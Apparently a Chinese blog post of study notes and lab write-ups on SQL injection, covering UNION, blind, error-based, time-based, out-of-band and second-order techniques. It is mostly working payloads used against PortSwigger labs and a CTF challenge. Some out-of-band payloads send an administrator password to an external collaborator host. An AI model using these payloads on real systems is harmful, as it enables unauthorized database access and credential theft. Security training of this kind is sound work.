---
title: SQLi
date: 2026-12-16
---

# SQL 注入（SQLi）

## 原理

SQLi 又叫 SQL 注入，其原理是后端将攻击者输入的值拼接进 SQL 查询语句，使输入被当作 SQL 语法解析，导致攻击者可以获取，甚至修改数据库中的数据。

例如一个购物应用，将商品按不同类别展示。当用户点击“礼物”类别时，浏览器会请求输入：

```text
https://insecure-website.com/products?category=Gifts
```

这会导致应用程序进行 SQL 查询，从数据库中检索相关产品的详细信息：

```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```

该限制 `released = 1` 被用来隐藏未发布的产品。对于未发布的产品，我们可以假设 `released = 0`。

该应用程序未实现任何针对 SQL 注入攻击的防御措施。这意味着攻击者可以构造以下攻击，例如：

```text
https://insecure-website.com/products?category=Gifts'--
```

这会导致 SQL 查询：

```sql
SELECT * FROM products WHERE category = 'Gifts'--' AND released = 1
```

`--` 是 SQL 中的注释。这意味着查询的其余部分被解读为一条注释，实际上将其移除。在此示例中，这意味着查询不再包含 `AND released = 1`。因此，所有产品都会被展示，包括尚未发布的产品。

### 例 1：WHERE 子句中存在的 SQL 注入漏洞，允许检索隐藏数据

该题让我们将页面所有的内容显示出来，题目给我们提供了后端的 SQL 查询语句：

```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```

WHERE 后面是一个布尔表达式，就是在表中检索所有符合 Gifts 类别和 `released = 1` 可供显示的。

所以只要让 where 返回的为真，且我们要的内容没被过滤就可以了，所以 payload 是：

```text
' or 1=1 --
```

拼接后：

```sql
SELECT * FROM products WHERE category = ' ' or 1=1 -- ' AND released = 1
```

等价于：

```sql
SELECT * FROM products WHERE category = ' ' or 1=1
```

`1=1` 永真，所以 where 为真，所以等价于：

```sql
SELECT * FROM products
```

即查询这个表中的所有内容。

![2026_12_16_1.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_16_1.png)

### 例 2：允许绕过登录的 SQL 注入漏洞

该题与上一题的逻辑一样，没有过滤，直接拼接语句，查询语句相似，所以输入账号然后闭合再用注释将密码的部分注释掉，这样就可以达到免密登录的效果。

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_16_2.png)

## SQL 注入 UNION 攻击（联合注入）

如果确认了存在sqli，那么可以使用 `UNION` 关键字从数据库中的其他表检索数据。这通常被称为 SQL 注入 UNION 攻击。

该关键字允许您执行一个或多个额外查询，并将结果附加到原始查询中。例如 `UNION SELECT`：

```sql
SELECT a, b FROM table1 UNION SELECT c, d FROM table2
```

此 SQL 查询返回一个包含table1两个列的单一结果集，包含来自 a和b 的列值，以及table2中的c列和d列 。

要让UNION查询正常工作，必须满足两个关键要求：

- 各个查询必须返回相同数量的列。
- 每个列中的数据类型必须在各个查询之间兼容。

### 确定所需列数

在执行UNION 联合注入时，有两种有效的方法可以确定原始查询返回了多少列。

一种方法是注入一系列 `ORDER BY` 列子句，并递增指定的列索引直到出现错误。例如，如果注入点是原始查询 WHERE 子句内的引号字符串，您需要提交：

```sql
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--
etc.
```

这一系列有效载荷修改了原始查询，使结果按结果集中的不同列排序。子句中的列可以通过其索引指定，因此无需知道任何列的名称。当指定的列索引超过结果集中的实际列数时，数据库会返回错误，例如：

```
The ORDER BY position number 3 is out of range of the number of items in the select list.
```

第二种方法涉及提交一系列有效载荷，`UNION SELECT` 指定不同数量的空值：

```sql
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT NULL,NULL,NULL--
etc.
```

如果空值的数量与列数不匹配，数据库会返回错误，例如：

```
All queries combined using a UNION, INTERSECT or EXCEPT operator must have an equal number of expressions in their target lists.
```

### 例题1：SQL 注入 UNION 攻击，确定查询返回的列数

这题只是让我找出这个表有多少列，所以用order by 和union select NULL可以测出来

![2026_12_19_1.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_19_1.png)

![2026_12_19_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_19_2.png)

## 数据库专用语法

在 Oracle（甲骨文）上，每次 `SELECT` 查询都必须使用 `FROM` 关键字并指定一个有效的表。Oracle 上有一个名为 `dual` 的内置表，可以用于这个目的。所以在 Oracle 上注入的查询需要看起来像：

```sql
' UNION SELECT NULL FROM DUAL--
```

所描述的有效载荷使用双破折号注释序列，在注入点之后对原始查询的剩余部分进行注释。在 MySQL 中，双破折号序列后必须跟一个空格。或者，也可以使用哈希字符 `#` 来标识注释。

有关数据库特定语法的更多细节，请参见 SQL 注入速查表（文章结尾）。

## 查找具有实用数据类型的列

SQL 注入 UNION 攻击使您能够从注入查询中获取结果。你想要检索的有趣数据通常是字符串形式。这意味着您需要在原始查询结果中找到一个或多个列，其数据类型为字符串数据或与字符串数据兼容。

确定所需列数后，您可以探测每个列，测试其是否能保存字符串数据。您可以提交一系列负载，这些负载依次为每一列输入字符串值。例如，如果查询返回四列，您需要提交：

```sql
' UNION SELECT 'a',NULL,NULL,NULL--
' UNION SELECT NULL,'a',NULL,NULL--
' UNION SELECT NULL,NULL,'a',NULL--
' UNION SELECT NULL,NULL,NULL,'a'--
```

如果列数据类型与字符串数据不兼容，注入的查询将导致数据库错误，例如：

```
Conversion failed when converting the varchar value 'a' to data type int.
```

如果没有发生错误，且应用程序响应包含包括注入字符串值在内的额外内容，那么相关列适合用于检索字符串数据。

### 例题2：SQL 注入 UNION 攻击，查找包含文本的列

该题目让我们用指定的文本测试出回显位，该指定文本叫pxu8VQ。所以用该方法一个个试就可以了 `' UNION SELECT 'a',NULL,NULL,NULL--`

![2026_12_19_3.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_19_3.png)

## 使用 UNION 联合注入获取数据库中的数据

当你确定了原始查询返回的列数，并找到哪些列可以回显数据时，你就可以检索到数据库的数据了。

假设：

- 原始查询返回两列，这两个列都可以存储字符串数据。
- 注入点是子句内引号的WHERE字符串。
- 数据库包含一个名为users的表，列为username和password

在此示例中，可以通过提交输入来检索users表的内容：

```sql
' UNION SELECT username, password FROM users--
```

为了执行此攻击，你需要知道users有一个名为username和password的两列的表被调用。没有这些信息，你只能猜测这些表和列的名称。所有现代数据库都提供了检查数据库结构并确定其包含哪些表和列的方法。

### 例题3：SQL 注入 UNION 攻击，从其他表检索数据

该题目让我们获取administrator这个账号的密码，且给我提供了列名，表名，所以我们就不用去查找了。直接查找当前表的两个列的数据即可，`'union+select+username,password+from+users+--+`

![2026_12_19_4.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_19_4.png)

## 在单一列中检索多个值

在某些情况下，前一个示例中的查询可能只返回单一列。

可以通过将多个值串接在一起，在该单一列中同时检索多个值。你可以包含分隔符，以便区分合并后的值。例如，在 Oracle 上，你可以提交以下输入：

```sql
' UNION SELECT username || '~' || password FROM users--
```

查询结果包含所有用户名和密码，例如：

```
...
administrator~s3cure
wiener~peter
carlos~montoya
...
```

### 例题4：SQL 注入 UNION 攻击，在单一列中检索多个值

这题让我们在一个查询中查到两个列的值，用这个方法 `' UNION SELECT username || '~' || password FROM users--`

![2026_12_19_5.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_19_5.png)

## 在 SQL 注入攻击中检查数据库

要利用 SQL 注入漏洞，通常需要查找有关数据库的信息。这包括：

- 数据库软件的类型和版本。
- 数据库中包含的表和列。

### 查询数据库类型和版本

你可以通过注入特定提供者的查询来确定数据库类型和版本，看看其中一个是否有效

以下是一些用于确定某些流行数据库类型数据库版本的查询：

| 数据库类型 | 查询 |
| --- | --- |
| Microsoft，MySQL | `SELECT @@version` |
| Oracle | `SELECT * FROM v$version` |
| PostgreSQL | `SELECT version()` |

例如，你可以使用以下输入进行攻击：

```sql
' UNION SELECT @@version--
```

这可能会返回以下输出。在这种情况下，您可以确认数据库为 Microsoft SQL Server，并查看所使用的版本：

```
Microsoft SQL Server 2016 (SP2) (KB4052908) - 13.0.5026.0 (X64)
Mar 18 2018 09:11:49
Copyright (c) Microsoft Corporation
Standard Edition (64-bit) on Windows Server 2016 Standard 10.0 <X64> (Build 14393: ) (Hypervisor)
```

### 例题5：SQL 注入攻击，在 Oracle 上查询数据库类型和版本

该题让我们查找该数据库的版本，我们使用v$version来查找，但我们得先确认有多少列，用该方法 `'+UNION+SELECT+'abc','def'+FROM+dual--` 然后用 `'+UNION+SELECT+BANNER,+NULL+FROM+v$version--` 即可显示数据库版本

![2026_12_19_6.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_19_6.png)

### 例题6：SQL 注入攻击，在 MySQL 和 Microsoft 上查询数据库类型和版本

原理和例题5差不多，但用 `'union+select+NULL,NULL+--+` 测出多少列，再用 `'union+select+@@version,version()+--+` 显示版本

![2026_12_19_7.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_19_7.png)

## 列出数据库内容

### 信息架构（information_schema）

大多数数据库类型（Oracle 除外）都有一组称为信息架构的视图。这为数据库提供信息。

例如 `information_schema.tables`，您可以查询以列出数据库中的表：

```sql
SELECT * FROM information_schema.tables
```

这会返回如下这样的输出：

```
TABLE_CATALOG  TABLE_SCHEMA  TABLE_NAME  TABLE_TYPE
=====================================================
MyDatabase     dbo           Products    BASE TABLE
MyDatabase     dbo           Users       BASE TABLE
MyDatabase     dbo           Feedback    BASE TABLE
```

该输出表明存在三个表，分别称为 Products、Users 和 Feedback。

然后您可以查询 `information_schema.columns` 列出单个表中的列：

```sql
SELECT * FROM information_schema.columns WHERE table_name = 'Users'
```

这会返回如下这样的输出：

```
TABLE_CATALOG  TABLE_SCHEMA  TABLE_NAME  COLUMN_NAME  DATA_TYPE
=================================================================
MyDatabase     dbo           Users       UserId       int
MyDatabase     dbo           Users       Username     varchar
MyDatabase     dbo           Users       Password     varchar
```

此输出显示指定表中的列以及每个列的数据类型。

### 例题7：SQL 注入攻击，列出非 Oracle 数据库中的数据库内容

该题让我们在 sql 数据库中找 administrator 的密码，我们先测试是否存在 sqli，并且回显位是哪个，还有是什么类型的 sql 数据库。

经过测试发现有两个列，两个列都是回显位，然后 `version()` 输出版本，所以后端的数据库类型是 PostgreSQL。

![2026_12_20_1.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_20_1.png)

然后就查有哪些表：

```
'union+select+table_name,null+from+information_schema.tables+--+
```

但发现输出了很多表，经过观察除了 `pg_*`、`information_schema` 自身这些系统表或视图外，只剩一个表 `users_fxetmc`。所以这个就是我们要查的表。

![2026_12_20_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_20_2.png)

找到目标的表后就要查找表中有哪些列，用：

```
'union+select+column_name,null+from+information_schema.columns+where+table_name+=+'users_fxetmc'
```

发现有三个列。

![2026_12_20_3.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_20_3.png)

观察这三个列发现其中 `username_brxrtk` 和 `password_fkrbge` 是我们需要的，所以现在直接查这两个列中的内容，用：

```
'union+select+password_fkrbge,username_brxrtk+from+users_fxetmc+--+
```

然后就获得目标的账号和密码了。

![2026_12_20_4.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_20_4.png)

### 列出 Oracle 数据库的内容

在 Oracle 上，你可以找到如下相同的信息：

您可以通过 `all_tables` 查询列出表：

```sql
SELECT * FROM all_tables
```

您可以通过 `all_tab_columns` 查询列出列：

```sql
SELECT * FROM all_tab_columns WHERE table_name = 'USERS'
```

### 例题8：SQL 注入攻击，列出 Oracle 上的数据库内容

这题还是让我们获取 administrator 的密码，所以还是测有多少个列，哪个是回显位，查版本号看后端跑的是哪个类型的 sql 数据库。

用：

```
'union+select+'1','2'+FROM+dual+--+
```

查回显位和有多少个列。

![2026_12_20_5.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_20_5.png)

经过测试：

```
'union+select+banner,null+from+v$version+--+
```

发现后端用的是 Oracle，然后就开始查表，用：

```
'union+select+table_name,null+from+all_tables+--+
```

![2026_12_20_6.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_20_6.png)

发现给了很多表，根据上一题的经验，猜测这里还是有很多内置表，所以过滤掉没有 user 的，发现 `USERS_ZXFXNI` 是我们的目标表，所以直接查这个表有哪些列，用：

```
'union+select+column_name,null+from+all_tab_columns+where+table_name+=+'USERS_ZXFXNI'+--+
```

![2026_12_20_7.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_20_7.png)

查到列后，查 `USERNAME_GDQQKV` 列和 `PASSWORD_DWAKZA` 列中的内容，获得 administrator 的账户和密码。

![2026_12_20_8.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_20_8.png)

## 什么是盲 SQL 注入？

当应用程序受到 SQL 注入攻击时，但响应不包含 SQL 查询的结果或任何数据库错误的信息，这时候 union 注入攻击就没有用了，这时候就要用到 sql 盲注。

### 通过触发条件响应来利用盲 SQL 注入

考虑一个使用跟踪 Cookie 收集使用数据分析的应用程序。对应用程序的请求包含如下 cookie 头：

```
Cookie: TrackingId=u5YD3PapBcR4lN3e7Tj4
```

当处理包含 cookie 的请求时，应用程序会使用 SQL 查询 TrackingId 来确定该用户是否为已知用户：

```sql
SELECT TrackingId FROM TrackedUsers WHERE TrackingId = 'u5YD3PapBcR4lN3e7Tj4'
```

此查询存在 SQL 注入的漏洞，但查询结果不会返回给用户。然而，应用程序的行为会根据查询是否返回任何数据而有所不同。如果你提交已识别的查询，查询会返回数据，并在回复中显示“欢迎回来”的信息。

这种行为足以利用盲 SQL 注入漏洞。您可以通过根据注入的条件触发不同响应来获取信息。

为了理解该漏洞如何工作，假设发送了两个请求，依次包含以下 cookie 值：

```
…xyz' AND '1'='1
…xyz' AND '1'='2
```

这些值中的第一个值会导致查询返回结果，因为注入的条件为真。因此 `AND '1'='1`，会显示“欢迎回来”消息。

第二个值会导致查询不返回任何结果，因为注入的条件为假。“欢迎回来”的信息并不是显示。

这使我们能够确定任何单一注入条件的答案，并逐块提取数据。

例如，假设有一个名为 Users 的表，列为 Username 和 Password，以及一个名为 Administrator 的用户。您可以通过发送一系列输入，逐个字符测试密码来确定该用户的密码。

为此，请从以下输入开始：

```
xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) > 'm
```

这返回“欢迎回来”消息，表示注入的条件为真，因为密码的第一个字符大于 m。

接下来，我们发送以下输入：

```
xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) > 't
```

这不会返回“欢迎回来”消息，表示注入的条件为假，因为密码的第一个字符不大于 t。

最终，我们发送以下输入，返回“欢迎回来”消息，从而确认密码的第一个字符是 s：

```
xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) = 's
```

我们可以继续这个过程，直到获取用户 Administrator 的完整密码。

### 例题9：带条件响应的盲 SQL 注入

该题给我们提供了数据库名，表名，列名，让我们查 Administrator 的密码。

测试发现的确存在布尔盲注，`***'AND 1=1 -- 返回welcome`，`***'AND 1=2 -- 则没有`。

然后我们验证一下，

```
' AND (SELECT 'a' FROM users LIMIT 1)=a --  
```

结果为真，确认存在名为 users 的表。

```
' AND (SELECT 'a' FROM users WHERE username='administrator')=a -- 
```

结果为真，确认存在名为 administrator 的用户。

下一步是确定用户密码中有多少字符。

```
AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>1)=a -- 
```

为真，确认密码长度大于 1 个字符。经过后面的测试得出密码长度为 20。

然后用

```
' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')=a -- 
```

获取密码，这边用 bp 的爆破去获取密码，懒得写脚本。

![2026_12_21_1.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_21_1.png)

![2026_12_21_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_21_2.png)

然后按照顺序拼出密码就好了。

## SQL 注入盲注笔记

### 布尔盲注：CASE WHEN 条件报错

我们在测试是否存在布尔盲注时，除了用 `' and 1=1 --` 和 `' and 1=2 --` 成对对照，也还能用：

```sql
' and (select case when (1=1) then 1/0 else 'a' end)='a'
```

这个 payload 的原理是：当我们可控的条件为真时，它会计算 `1/0`；0 不能作除数，在 SQL Server / PostgreSQL / Oracle 上必然报错（MySQL 返回 NULL，不报错），把真假差异放大成报错页。在页面差异太弱、看不出来时，它更容易判断条件的真假。

该 payload 对应的查列 payload 为：

```sql
' and (select case when (Username = 'Administrator' and substring(Password, 1, 1) > 'm') then 1/0 else 'a' end from Users)='a
```

### 例 10：带条件错误的盲 SQL 注入

该题还是给了我们表名、列名，让我们查找 administrator 的密码。我们先测试是否存在布尔盲注：

1. 先用 `'` 测试了存在 SQL 注入。
2. 然后用两个 `'`（也就是 `''`）将语法闭合，让它不报错；其实也可以用 `--` 注释，效果一样。
3. 然后用 `'||null||'` 连接符塞一个 null，测试可用。
4. 然后用 `'||(select '')||'`，发现报错了，猜测可能不是 MySQL 数据库。
5. 然后用 `'||(select '' from dual)||'`，发现没报错，说明是 Oracle 数据库。
6. 然后测试题目给的表是否可用：`'||(select '' from users where rownum = 1)||'`（rownum 是 Oracle 数据库的默认列），没报错说明这个表是存在的。
7. 然后测试列是否存在：`'||(select case when (1=1) then to_char(1/0) else '' end from users where username='administrator')||'`。

然后查询语句基本就成形了，接下来查询密码的长度：

```sql
'||(select case when length(password)=20 then to_char(1/0) else '' end from users where username='administrator')||'
```

![2026_12_22_1.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_22_1.png)

然后稍微变形一下，查找密码的第一个字符是什么：

```sql
'||(select case when substr(password,1,1)='a' then to_char(1/0) else '' end from users where username='administrator')||'
```

![2026_12_22_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_22_2.png)

然后进一步爆破：

![2026_12_22_3.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_22_3.png)

然后把结果按照顺序拼起来，就获得密码了。

## 报错注入

数据库配置错误有时会导致应用返回详细的错误信息，而这些信息可能对攻击者有用。比如，向参数 id 注入一个单引号后，页面出现如下错误：

```
Unterminated string literal started at position 52 in SQL SELECT * FROM tracking WHERE id = '''. Expected char
```

这条错误显示了应用用我们的输入拼接出的完整 SQL 查询，也说明注入点位于单引号字符串内部。这样一来，构造有效的恶意负载会更容易；同时，把语句剩余部分注释掉，可以防止多余的引号破坏语法。

有时，你还可以促使应用生成包含查询返回数据的错误信息。这实际上把原本只能盲注的漏洞变成了“可见”的漏洞。可以用 `CAST()` 函数做到这一点，它允许把一种数据类型转换为另一种。例如，假设查询中包含以下语句：

```sql
CAST((SELECT example_column FROM example_table) AS int)
```

通常，你试图读取的数据是字符串；尝试把它转换成不兼容的类型（例如 `int`）可能产生类似下面的错误：

```
ERROR: invalid input syntax for type integer: "Example data"
```

当字符数限制导致无法触发条件响应时，这种查询也可能非常有用。

### 例 11：可视化基于错误的 SQL 注入

这题也是给了我们表名和列名，让我们查找 administrator 的密码，不过用的是报错注入的方法。

先用 `'` 测试，确认存在 SQL 注入，且报错页面回显了详细的 SQL 错误信息，从报错信息中可以看出来用的是 PostgreSQL 数据库。

然后用 `' and 1=cast(abc as int) --`，可以看到回显了 abc。

那么用 `' and 1=cast((select username from users limit 1) as int) --` 可以查出第一个用户名（用 `limit 1` 是因为无法同时显示所有内容；去掉 cookie 值是因为长度超出上限了）。

![2026_12_22_4.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_22_4.png)

把 username 换成 password，就获得 Administrator 用户的密码了。

![2026_12_22_5.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_22_5.png)

## 时间盲注

如果应用程序在执行 SQL 查询时遇到数据库错误并能妥善处理，响应就不会有任何差别。在这种情况下，前面那种诱导条件错误的技术就不起作用。

此时通常可以依据注入条件为真还是为假来触发时间延迟，从而利用盲 SQL 注入漏洞。因为 SQL 查询通常由应用程序同步执行，延迟查询的执行也会延迟 HTTP 响应，所以可以通过接收 HTTP 响应所需的时间来判断注入条件的真假。

触发时间延迟的方法取决于数据库类型。例如，在 Microsoft SQL Server 上，可以这样测试条件，并在条件为真时触发延迟：

```sql
'; IF (1=2) WAITFOR DELAY '0:0:10'--
'; IF (1=1) WAITFOR DELAY '0:0:10'--
```

第一条输入不会触发延迟，因为条件 `1=2` 为假；第二条会触发 10 秒延迟，因为 `1=1` 为真。

利用这种技术，可以每次只测试一个字符，逐个字符地检索数据：

```sql
'; IF (SELECT COUNT(Username) FROM Users WHERE Username = 'Administrator' AND SUBSTRING(Password, 1, 1) > 'm') = 1 WAITFOR DELAY '0:0:{delay}'--
```

### 例 12：带有时间延迟和信息检索功能的盲 SQL 注入

这题也是给了我们表名和列名，让我们查找 administrator 的密码。

用 `'||pg_sleep(3)--` 测试出存在时间盲注，且后端用的是 PostgreSQL 数据库。

然后用 `' %3Bselect case when (1=1) then pg_sleep(3) else pg_sleep(0) end --` 找到查询 payload 的雏形（`%3B` 是 `;`，这里用了 SQL 的堆叠注入）。

![2026_12_22_6.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_22_6.png)

然后用 `'%3Bselect case when(username='administrator' AND LENGTH(password)>19) then pg_sleep(3) else pg_sleep(0) end from users --` 测试出密码的长度。

最后用 `'%3Bselect case when(username='administrator' AND substr(password,1,1)='a') then pg_sleep(3) else pg_sleep(0) end from users --` 跑脚本，最后做出来。

![2026_12_22_7.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_22_7.png)

然后进一步爆破，然后将密码拼起来就好。

## 利用带外（OAST）技术进行盲 SQL 注入

应用程序可能像前面的例子那样执行同一条 SQL 查询，但改为异步：它在原线程中继续处理用户请求，另开一个线程带着 tracking cookie 去执行查询。此时查询仍存在 SQL 注入漏洞，但前面讲过的技术都失效了——响应既不取决于查询是否返回数据，也不取决于是否报错或耗时多久。

这时，通常可以通过让我们控制的系统产生带外网络交互，来利用盲 SQL 注入。交互可以由注入条件的真假触发，因此能一次推断一部分信息；更直接的做法是，让数据随网络交互外带出来。

可用的网络协议有多种，但最有效的是 DNS。因为生产系统运行离不开 DNS 查询，很多生产网络允许 DNS 查询自由出站。

最简单、最可靠的带外工具是 Burp Collaborator。它是一台服务器，自己实现了多种网络服务（包括 DNS），能检测你是否收到交互。发送单个 payload 后，只要发生任何网络交互，它都能发现并记录。Burp Suite Professional 已内置客户端，开箱即用；详见 Burp Collaborator 文档。

触发 DNS 查询的写法取决于数据库类型。例如，在 Microsoft SQL Server 上可以用：

```sql
'; exec master..xp_dirtree '//0efdymgw1o5w9inae8mg4dfrgim9ay.burpcollaborator.net/a'--
```

这会让数据库去解析下面这个域名：

```
0efdymgw1o5w9inae8mg4dfrgim9ay.burpcollaborator.net
```

在 Burp Collaborator 里生成一个唯一子域，再轮询 Collaborator 服务器，就能确认何时收到了 DNS 查询。

### 例 13：带外交互的盲 SQL 注入

该题已经默认跑的是 Oracle 数据库了，所以用：

```sql
'+union+select+extractvalue(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//BURP-COLLABORATOR-SUBDOMAIN/">+%25remote%3b]>'),'/l')+FROM+dual--
```

![2026_12_22_8.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_22_8.png)

这个 payload 利用了 XXE（外部实体注入），然后解析了这个 url，所以 Burp Collaborator 能收到 DNS 查询。但好像因为我用的是校园网，可能有神秘力量，导致我没收到任何的结果。

确认了触发带外交互的方法后，你可以使用带外通道从易受攻击的应用程序中提取数据。例如：

```sql
'; declare @p varchar(1024);set @p=(SELECT password FROM users WHERE username='Administrator');exec('master..xp_dirtree "//'+@p+'.cwcsgt05ikji0n1f2qlzn5118sek29.burpcollaborator.net/a"')--
```

此输入读取 Administrator 用户密码，附加唯一的协作者子域，并触发 DNS 查询。此查询允许你查看捕获的密码：

```
S3cure.cwcsgt05ikji0n1f2qlzn5118sek29.burpcollaborator.net
```

带外（OAST）技术是检测和利用盲目 SQL 注入的强大手段，因为成功概率高且能够直接在带外通道内窃取数据。因此，即使在其他盲利用技术有效的情况下，OAST 技术通常更为可取。

```sql
'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//'||(SELECT+password+FROM+users+WHERE+username%3d'administrator')||'.7jra5bn02cqh39rpm4j0oalp5gb8zzno.oastify.com/">+%25remote%3b]>'),'/l')+FROM+dual--
```

### 例 14：盲 SQL 注入与带外数据外泄

```sql
'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//'||(SELECT+password+FROM+users+WHERE+username%3d'administrator')||'.BURP-COLLABORATOR-SUBDOMAIN/">+%25remote%3b]>'),'/l')+FROM+dual--
```

![2026_12_22_9.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_22_9.png)

在 Burp Collaborator 面板中获得密码：

![2026_12_22_x.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_22_x.png)

## 二阶 SQL 注入（二次注入）

当应用程序处理来自 HTTP 请求的用户输入，并以不安全的方式把该输入拼接进 SQL 查询时，就会发生一阶 SQL 注入。

二阶 SQL 注入则发生在应用程序从 HTTP 请求中获取用户输入，并把输入存储起来留待日后使用的时候。这通常表现为把输入存入数据库，但存入的那一刻不会出现漏洞。此后，当应用程序处理另一个 HTTP 请求时，它会取出这些已存储的数据，并以不安全的方式把这些数据拼接进 SQL 查询。因此，二阶 SQL 注入也被称为存储 SQL 注入。

二阶 SQL 注入通常发生在这样的场景中：开发者已经知道存在 SQL 注入漏洞，因此在把输入最初写入数据库时就对它做了安全处理。之后这些数据被取出使用时，开发者会认为它们是安全的，因为此前已经安全地存入数据库了。但此时的处理方式并不安全，因为开发者错误地认为这些数据可信。

## 例 15：例 [RCTF2015]EasySQL

题目链接：https://buuoj.cn/challenges#[RCTF2015]EasySQL

注册一个 `1"` 账号

![2026_12_23_1.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_23_2.png)

登录之后修改密码，发现sql语句报错，并且用户名使用双引号闭合的

![2026_12_23_3.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_23_3.png)

重新注册如下用户，并且登录，修改密码，成功报错出当前数据库下的表

```sql
1"||(updatexml(1,concat(0x7e,(select(group_concat(table_name))from(information_schema.tables)where(table_schema=database()))),1))#
```

![2026_12_23_4.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_23_4.png)

新注册如下用户，并且登录，修改密码，成功报错出flag表下面的字段

```sql
1"||(updatexml(1,concat(0x7e,(select(group_concat(column_name))from(information_schema.columns)where(table_name='flag'))),1))#
```

![2026_12_23_5.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_23_5.png)

发现flag表的flag是假的

```sql
1"||(updatexml(1,concat(0x7e,(select(group_concat(flag))from(flag))),1))#
```

![2026_12_23_6.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_23_6.png)

换users表试试，找到flag相关字段real_flag_1s_her

```sql
1"||(updatexml(1,concat(0x7e,(select(group_concat(column_name))from(information_schema.columns)where(table_name='users'))),1))#
```

![2026_12_23_7.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_23_7.png)

查询users表中的real_flag_1s_here字段内容，发现存在很多

```sql
1"||(updatexml(1,concat(0x7e,(select(group_concat(real_flag_1s_here))from(users))),1))#
```

![2026_12_23_8.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_23_8.png)

那么使用regexp匹配f开头的内容，获取flag的前半段（报错注入通常有长度限制，最长输出32位）

```sql
1"||(updatexml(1,concat(0x7e,(select(group_concat(real_flag_1s_here))from(users)where(real_flag_1s_here)regexp('^f'))),1))#
```

![2026_12_23_9.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_23_9.png)

由于substr、mid、left、right被过滤了，通过reverse反转字符可以获得后面部分内容

```sql
1"||(updatexml(1,concat(0x7e,reverse((select(group_concat(real_flag_1s_here))from(users)where(real_flag_1s_here)regexp('^f')))),1))#
```

![2026_12_23_10.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_23_10.png)

## 检查数据库

SQL 语言的许多核心特性在各大主流数据库平台上实现方式相同，因此许多检测和利用 SQL 注入漏洞的方法在不同类型的数据库上工作方式也完全相同。

不过，常见数据库之间也存在大量差异。这意味着某些检测和利用 SQL 注入的技术在不同平台上的工作方式不同，例如：

- 字符串拼接语法。
- 注释。
- 批量（堆叠）查询。
- 平台专用 API。
- 错误信息。

延伸阅读：SQL 注入速查表

发现 SQL 注入漏洞后，获取数据库相关信息通常很有用，这些信息有助于你利用该漏洞。

你可以查询数据库的版本详情，具体方法因数据库类型而异；因此，只要找到一种有效的方法，就能推断出数据库类型。例如，在 Oracle 上可以执行以下查询：

```sql
SELECT * FROM v$version
```

你还可以识别数据库中存在哪些表以及这些表包含哪些列。例如，在大多数数据库中，可以执行以下查询来列出这些表：

```sql
